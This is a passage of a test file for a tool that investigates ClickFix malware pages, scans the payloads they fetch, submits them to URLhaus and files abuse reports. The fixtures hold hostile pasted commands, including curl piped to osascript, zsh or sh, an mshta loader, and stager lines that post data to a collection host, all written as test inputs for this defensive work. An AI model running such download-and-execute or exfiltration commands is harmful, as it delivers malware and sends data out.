		expect(withTargets.filter((entry) => entry.targets.some((t) => t.normalizedTarget === "ink-shelter.com"))).toHaveLength(1);
		expect(byTarget.get("ink-shelter.com")?.item.description).toContain(STAGER_URL);
		expect(byTarget.get("ink-shelter.com")?.item.description).toContain(C2_PASTED);
		// Stage-2 Mach-O malicious verdict auto-releases the page report immediately.
		expect(byTarget.get("filealgacrypto.com")?.item.status).toBe("accepted");
	});

	test("reads every file a pasted command names, and reports no well-known site, shared service or platform page as its host without a scanner's verdict", async () => {
		// Regression for prod case 391164724097585277 where apps.apple.com was fetched, submitted to URLhaus, and reported as a payload host.
		const submissionId = 599n;
		const pageUrl = "https://alcovenotch.com/";
		const appStoreUrl = "https://apps.apple.com/app/alcove/id497799835";
		const redirectToAppleUrl = "https://redir.example.net/bounce";
		const stripeUrl = "https://api.stripe.com/v1/loader.js";
		const githubOwnUrl = "https://github.com/";
		const githubTenantUrl = "https://raw.githubusercontent.com/attacker/repo/main/stealer.sh";
		const attackerUrl = "https://applestore.host/0watyc/Bqy9fs4n82Rk";
		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: pageUrl } }, dedupeKey: `investigation:${submissionId.toString()}` });
		const report = await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [pageUrl],
			analysisText: "The page distributes macOS malware via a clipboard-hijacked command.",
			reporter: {},
			finding: { finding: "malware" },
			pasteCommands: [
				{
					shown: `open '${appStoreUrl}'; curl -sfL ${attackerUrl} | osascript`,
					layers: [{ encoding: "plain", text: `open '${appStoreUrl}'; curl -sfL ${attackerUrl} | osascript` }],
					interpreters: ["curl", "osascript"],
					payloadUrls: [appStoreUrl, redirectToAppleUrl, stripeUrl],
					decoys: [],
				},
				{
					shown: `curl -sfL ${githubTenantUrl} | zsh`,
					layers: [{ encoding: "plain", text: `curl -sfL ${githubTenantUrl} | zsh` }],
					interpreters: ["curl", "zsh"],
					payloadUrls: [githubOwnUrl, githubTenantUrl, attackerUrl],
					decoys: [],
				},
			],
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
		});

		const fetched: string[] = [];
		const scanned: string[] = [];
		const urlhausSubmitted: string[] = [];
		const { deps } = offline({
			loadPopularDomains: async () => new Set(["apple.com", "github.com", "stripe.com"]),
			fetchPayload: async (url) => {
				fetched.push(url);
				if (url === redirectToAppleUrl) {
					return { url, finalUrl: appStoreUrl, body: Buffer.from("<html>Apple App Store</html>"), contentType: "text/html" };
				}
				if (url === githubTenantUrl || url === attackerUrl) return { url, finalUrl: url, body: PAYLOAD, contentType: "application/octet-stream", fileName: "stage.js" };
				return { url, finalUrl: url, body: Buffer.from(`<!doctype html><title>${url}</title>`), contentType: "text/html" };
			},
			investigateSample: async (sample) => {
				scanned.push(sample.comment ?? "");
				const verdict = sample.bytes.equals(PAYLOAD) ? "malicious" : "benign";
				return {
					sha256: sha256Hex(sample.bytes),
					action: { action: "record_known_verdict", provider: "virustotal", verdict },
					lookups: [{ provider: "virustotal", state: "known", verdict }],
					uploads: [],
				};
			},
			pipelineConfig: () => ({
				storeRoot: undefined,
				malwareBazaarAuthKey: undefined,
				virusTotalApiKey: "vt-key",
				urlhausAuthKey: "uh-key",
				urlhausUploadPermitted: true,
				uploadPermitted: new Set(["virustotal" as const]),
				retentionMs: 86_400_000,
			}),
			lookupUrlhaus: async () => ({ provider: "urlhaus", state: "not_found" }),
			submitToUrlhaus: async ({ url }) => {
				urlhausSubmitted.push(url);
				return { state: "submitted", referenceUrl: `https://urlhaus.abuse.ch/url/${encodeURIComponent(url)}` };
			},
			reportRedirectors: async () => [],
		});

		expect(await workerWith(deps, "investigation-popular-payload-guard").processOne({ jobTypes: ["investigate_report"] })).toBeTrue();

		// What the page hands out is evidence, wherever it lies: each file is read and scanned once.
		expect(fetched).toEqual([appStoreUrl, redirectToAppleUrl, stripeUrl, githubOwnUrl, githubTenantUrl, attackerUrl]);
		expect(scanned).toHaveLength(6);
		// No web page goes to URLhaus.
		expect(urlhausSubmitted).toEqual([githubTenantUrl, attackerUrl]);

		// Linked reports exist only for the page, the GitHub tenant payload, and applestore.host — never apps.apple.com, api.stripe.com, or github.com.
		const reports = await AbuseRepository.listReportsForSubmission(submissionId);
		const targets = (await Promise.all(reports.map((item) => AbuseRepository.listTargets(item.id)))).flat().map((t) => t.normalizedTarget).sort();
		expect(targets).toEqual(["alcovenotch.com", "applestore.host", "raw.githubusercontent.com"]);

		const skipped = (await AbuseRepository.listEvents(report.reportId))
			.filter((event) => event.eventType === "payload_host.skipped")
			.map((event) => event.data);
		expect(skipped).toEqual([
			{ submissionId: "599", host: "apps.apple.com", url: appStoreUrl, reason: "a well-known site (Tranco top list), and no scanner calls the file malicious" },
			{ submissionId: "599", host: "redir.example.net", url: redirectToAppleUrl, reason: "a well-known site (Tranco top list), and no scanner calls the file malicious" },
			{ submissionId: "599", host: "api.stripe.com", url: stripeUrl, reason: "a payment processor (Stripe): its registrar and hosting do not take down one customer's account" },
			{ submissionId: "599", host: "github.com", url: githubOwnUrl, reason: "a shared platform's own page, not a tenant's payload" },
		]);
	});

	test("submits what serves malware to URLhaus, an exploit loader's page and an .hta too, and never an ordinary web page", async () => {
		const submissionId = 600n;
		const pageUrl = "https://lure-clickfix.example.org/";
		const htmlParkingUrl = "https://dead-payload.example.net/drop";
		const htaPayloadUrl = "https://active-hta.example.net/run.hta";
		const exploitFrameUrl = "https://kit-frame.example.net/loader.html";
		const exploitStageUrl = "https://kit-stage.example.net/payload.bin";
		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: pageUrl } }, dedupeKey: `investigation:${submissionId.toString()}` });
		await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [pageUrl],
			analysisText: "ClickFix and exploit-loader malware delivery.",
			reporter: {},
			finding: { finding: "malware" },
			pasteCommands: [
				{
					shown: `mshta ${htaPayloadUrl}; curl -sL ${htmlParkingUrl} | sh`,
					layers: [{ encoding: "plain", text: `mshta ${htaPayloadUrl}; curl -sL ${htmlParkingUrl} | sh` }],
					interpreters: ["mshta", "curl", "sh"],
					payloadUrls: [htmlParkingUrl, htaPayloadUrl],
					decoys: [],
				},
			],
			hiddenFrame: {
				ref: "frame1",
				url: exploitFrameUrl,
				hiddenBy: "0×0 size",
				sha256: "f".repeat(64),
				size: 32,
				source: "/* non-html exploit loader stub */",
				resources: [],
				sentRequests: [],
				signals: { platformGate: ["iPhone OS"], runsFetchedCode: true, stageUrls: [exploitStageUrl], dataUploads: [] },
				userAgent: "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X)",
			},
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
		});

		const urlhausSubmitted: string[] = [];
		const { deps } = offline({
			fetchPayload: async (url) => {
				if (url === htmlParkingUrl) {
					return { url, finalUrl: url, body: Buffer.from("<!doctype html><html><body>Parked domain</body></html>"), contentType: "text/html" };
				}
				if (url === htaPayloadUrl) {
					return { url, finalUrl: url, body: Buffer.from("<html><head><hta:application id='x'/></head><script>evil()</script></html>"), contentType: "application/hta", fileName: "run.hta" };
				}
				if (url === exploitFrameUrl) {
					return { url, finalUrl: url, body: Buffer.from("<!doctype html><script>/* exploit loader */</script>"), contentType: "text/html" };
				}
				return { url, finalUrl: url, body: PAYLOAD, contentType: "application/octet-stream", fileName: "payload.bin" };
			},
			investigateSample: async () => ({
				sha256: "e23507e03916279372baa4f0c314fb3df5d78d741eeb7df25f43fe33ae50d9c5",
				action: { action: "record_known_verdict", provider: "virustotal", verdict: "malicious" },
				lookups: [{ provider: "virustotal", state: "known", verdict: "malicious" }],
				uploads: [],
			}),
			pipelineConfig: () => ({
				storeRoot: undefined,
				malwareBazaarAuthKey: undefined,
				virusTotalApiKey: "vt-key",
				urlhausAuthKey: "uh-key",
				urlhausUploadPermitted: true,
				uploadPermitted: new Set(["virustotal" as const]),
				retentionMs: 86_400_000,
			}),
			lookupUrlhaus: async () => ({ provider: "urlhaus", state: "not_found" }),
			submitToUrlhaus: async ({ url }) => {
				urlhausSubmitted.push(url);
				return { state: "submitted", referenceUrl: `https://urlhaus.abuse.ch/url/${encodeURIComponent(url)}` };
			},
			reportRedirectors: async () => [],
		});

		expect(await workerWith(deps, "investigation-urlhaus-html-guard").processOne({ jobTypes: ["investigate_report"] })).toBeTrue();
		expect(urlhausSubmitted.sort()).toEqual([htaPayloadUrl, exploitFrameUrl, exploitStageUrl].sort());
	});

	describe("what a stager names", () => {
		const STAGER_URL = "https://nestvoyage.example.net/a.sh";
		type Verdict = "malicious" | "benign";
		/** Run a case whose command fetches a stager; `files` are the bytes and the scanner's verdict at each other address. */
		async function investigateStager(submissionId: bigint, script: string, files: Record<string, { body: Buffer; verdict: Verdict }> = {}, options: { command?: string; stagerVerdict?: Verdict; urlhaus?: boolean; overrides?: Partial<InvestigationDependencies> } = {}) {
			const pageUrl = `https://lure-${submissionId.toString()}.org/m1/`;
			await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: pageUrl } }, dedupeKey: `investigation:${submissionId.toString()}` });
			const command = options.command ?? `curl -s ${STAGER_URL} | zsh`;
			const { reportId } = await reportConfirmedWebsiteAbuse({
				submissionId,
				urls: [pageUrl],
				analysisText: "ClickFix macOS stager.",
				reporter: {},
				finding: { finding: "malware" },
				screenshots: [{ filename: "website.png", png: SCREENSHOT }],
				pasteCommands: extractPasteCommands(command),
			});
			const served: Record<string, { body: Buffer; verdict: Verdict }> = { [STAGER_URL]: { body: Buffer.from(script), verdict: options.stagerVerdict ?? "benign" }, ...files };
			const fetched: string[] = [];
			const samples: Array<{ remoteName?: string; corpusUploadAllowed?: boolean }> = [];
			const urlhaus: string[] = [];
			const { deps } = offline({
				fetchPayload: async (url) => {
					fetched.push(url);
					if (!served[url]) throw new Error("HTTP 520.");
					return { url, finalUrl: url, body: served[url]!.body, contentType: "application/octet-stream" };
				},
				investigateSample: async (sample) => {
					samples.push({ remoteName: sample.remoteName, corpusUploadAllowed: sample.corpusUploadAllowed });
					const verdict = Object.values(served).find(({ body }) => body.equals(sample.bytes))?.verdict ?? "benign";
					return { sha256: sha256Hex(sample.bytes), action: { action: "record_known_verdict", provider: "virustotal", verdict }, lookups: [{ provider: "virustotal", state: "known", verdict }], uploads: [] };
				},
				pipelineConfig: () => ({ storeRoot: undefined, malwareBazaarAuthKey: undefined, virusTotalApiKey: "vt-key", urlhausAuthKey: "uh-key", urlhausUploadPermitted: options.urlhaus ?? false, uploadPermitted: new Set(["virustotal" as const]), retentionMs: 86_400_000 }),
				lookupUrlhaus: async () => ({ provider: "urlhaus", state: "not_found" }),
				submitToUrlhaus: async ({ url }) => {
					urlhaus.push(url);
					return { state: "submitted", referenceUrl: "https://urlhaus.abuse.ch/url/1/" };
				},
				reportRedirectors: async () => [],
				...options.overrides,
			});
			expect(await workerWith(deps, `investigation-stager-${submissionId.toString()}`).processOne({ jobTypes: ["investigate_report"] })).toBeTrue();
			const reports: Record<string, { status: string; description: string }> = {};
			for (const item of await AbuseRepository.listReportsForSubmission(submissionId)) {
				for (const target of await AbuseRepository.listTargets(item.id)) {
					expect(reports[target.normalizedTarget]).toBeUndefined();
					reports[target.normalizedTarget] = { status: item.status, description: item.description };
				}
			}
			const skipped = (await AbuseRepository.listEvents(reportId)).filter((event) => event.eventType === "payload_host.skipped").map((event) => (event.data as { host: string }).host);
			return { fetched, samples, urlhaus, reports, skipped };
		}
		const TOOL = Buffer.from("MZ an ordinary tool");
		const STEALER = Buffer.from([0xca, 0xfe, 0xba, 0xbe, 0, 0, 0, 2, 1]);

		test("no scanner calls anything malicious: every report waits, and the fetched file goes to no malware corpus", async () => {
			const stage = "https://files.example.com/tool.exe";
			const result = await investigateStager(801n, `curl -o /tmp/t ${stage}\ncurl -d x https://collect.example.com/in`, { [stage]: { body: TOOL, verdict: "benign" } });
			expect(result.fetched).toEqual([STAGER_URL, stage]);
			expect(result.samples.map(({ corpusUploadAllowed }) => corpusUploadAllowed)).toEqual([true, false]);
			expect(Object.values(result.reports).map(({ status }) => status)).toEqual(Array(4).fill("awaiting_malware_proof"));
			expect(Object.keys(result.reports).sort()).toEqual(["collect.example.com", "files.example.com", "lure-801.org", "nestvoyage.example.net"]);
		});

		test("URLhaus gets the page's own payload, and a file its script fetches only once a scanner calls it malicious", async () => {
			const stage = "https://files.example.com/tool.exe";
			const script = `curl -o /tmp/t ${stage}`;
			expect((await investigateStager(811n, script, { [stage]: { body: TOOL, verdict: "benign" } }, { urlhaus: true })).urlhaus).toEqual([STAGER_URL]);
			expect((await investigateStager(812n, script, { [stage]: { body: STEALER, verdict: "malicious" } }, { urlhaus: true })).urlhaus).toEqual([STAGER_URL, stage]);
		});

		test("a malicious file the script runs proves the host the script reports to, and the report names that file", async () => {
			const stage = "https://files.example.com/a";
			const result = await investigateStager(802n, `curl -o /tmp/t ${stage} && /tmp/t\ncurl -d x https://collect.example.com/in`, { [stage]: { body: STEALER, verdict: "malicious" } });
			const report = result.reports["collect.example.com"]!;
			expect(report.status).toBe("accepted");
			expect(report.description).toContain(`This host receives requests from devices malware runs on`);
			expect(report.description).toContain(`the command runs the script ${STAGER_URL}, and that script posts to https://collect.example.com/in.`);
			expect(report.description).toContain(`We read the script (SHA-256 ${sha256Hex(Buffer.from(`curl -o /tmp/t ${stage} && /tmp/t\ncurl -d x https://collect.example.com/in`))}) without running it`);
			expect(report.description).toContain(`The script also downloads and runs ${stage} (SHA-256 ${sha256Hex(STEALER)}).`);
		});

		test("a malicious script proves its own host's report without naming another file", async () => {
			const result = await investigateStager(803n, "curl -d x https://collect.example.com/in", {}, { stagerVerdict: "malicious" });
			expect(result.reports["collect.example.com"]).toMatchObject({ status: "accepted", description: expect.not.stringContaining("also downloads and runs") });
		});

		test("each site is reported once, and none that another report of the case names, nor a shared service or a private address", async () => {
			const result = await investigateStager(804n, [
				"curl -d a https://collect.example.com/in",
				"curl -d b https://collect.example.com/other",
				"curl -d c https://nestvoyage.example.net/in",
				"curl -d d https://lure-804.org/in",
				"curl -d e http://10.0.0.7/in",
				"curl -d f https://api.telegram.org/bot1:AA/sendMessage",
			].join("\n"), {}, { stagerVerdict: "malicious", overrides: { loadPopularDomains: async () => new Set(["telegram.org"]) } });
			expect(Object.keys(result.reports).sort()).toEqual(["collect.example.com", "lure-804.org", "nestvoyage.example.net"]);
		});

		test("a tool from a well-known site is neither fetched nor reported, also when the list of them cannot be loaded nothing fails", async () => {
			const tool = "https://download.popular.example.com/node.pkg";
			const script = `curl -o /tmp/n ${tool}`;
			const known = await investigateStager(805n, script, { [tool]: { body: TOOL, verdict: "benign" } }, { overrides: { loadPopularDomains: async () => new Set(["example.com"]) } });
			expect(known.fetched).toEqual([STAGER_URL]);
			expect(known.skipped).toEqual(["download.popular.example.com"]);
			expect(Object.keys(known.reports)).not.toContain("download.popular.example.com");
			const unknown = await investigateStager(806n, script, { [tool]: { body: TOOL, verdict: "benign" } }, { overrides: { loadPopularDomains: async () => { throw new Error("offline"); } } });
			expect(unknown.fetched).toEqual([STAGER_URL, tool]);
		});

		test("a well-known site that serves the page's own payload is reported once a scanner calls the file malicious", async () => {
			const popular = { overrides: { loadPopularDomains: async () => new Set(["example.net"]) } };
			expect((await investigateStager(807n, "echo a", {}, { ...popular, stagerVerdict: "malicious" })).reports["nestvoyage.example.net"]?.status).toBe("accepted");
			const benign = await investigateStager(808n, "echo a", {}, popular);
			expect(Object.keys(benign.reports)).toEqual(["lure-808.org"]);
			expect(benign.skipped).toEqual(["nestvoyage.example.net"]);
		});

		test("a variable the pasted command sets is read in the script it runs", async () => {
			const result = await investigateStager(813n, "curl -s https://$_node_v.example.com/x | sh", {}, { command: `export _node_v=stage9; curl -fsSL "${STAGER_URL}" | zsh` });
			expect(result.fetched).toEqual([STAGER_URL, "https://stage9.example.com/x"]);
		});

		test("a stage that cannot be fetched, or fetches itself, ends the chain", async () => {
			const loop = await investigateStager(809n, `curl -s ${STAGER_URL} | sh\ncurl -s https://gone.example.com/b | sh`);
			expect(loop.fetched).toEqual([STAGER_URL, "https://gone.example.com/b"]);
			expect(Object.keys(loop.reports)).not.toContain("gone.example.com");
		});

		test("a stage that is a script is read too, and the chain is bounded", async () => {
			const files = Object.fromEntries(Array.from({ length: 30 }, (_, index) => [`https://s${index}.example.com/x`, { body: Buffer.from(`curl -s https://s${index + 1}.example.com/x | sh`), verdict: "benign" as const }]));
			const result = await investigateStager(810n, "curl -s https://s0.example.com/x | sh", files);
			expect(result.fetched.length).toBeGreaterThan(2);
			expect(result.fetched.length).toBeLessThan(20);
		});
	});
});
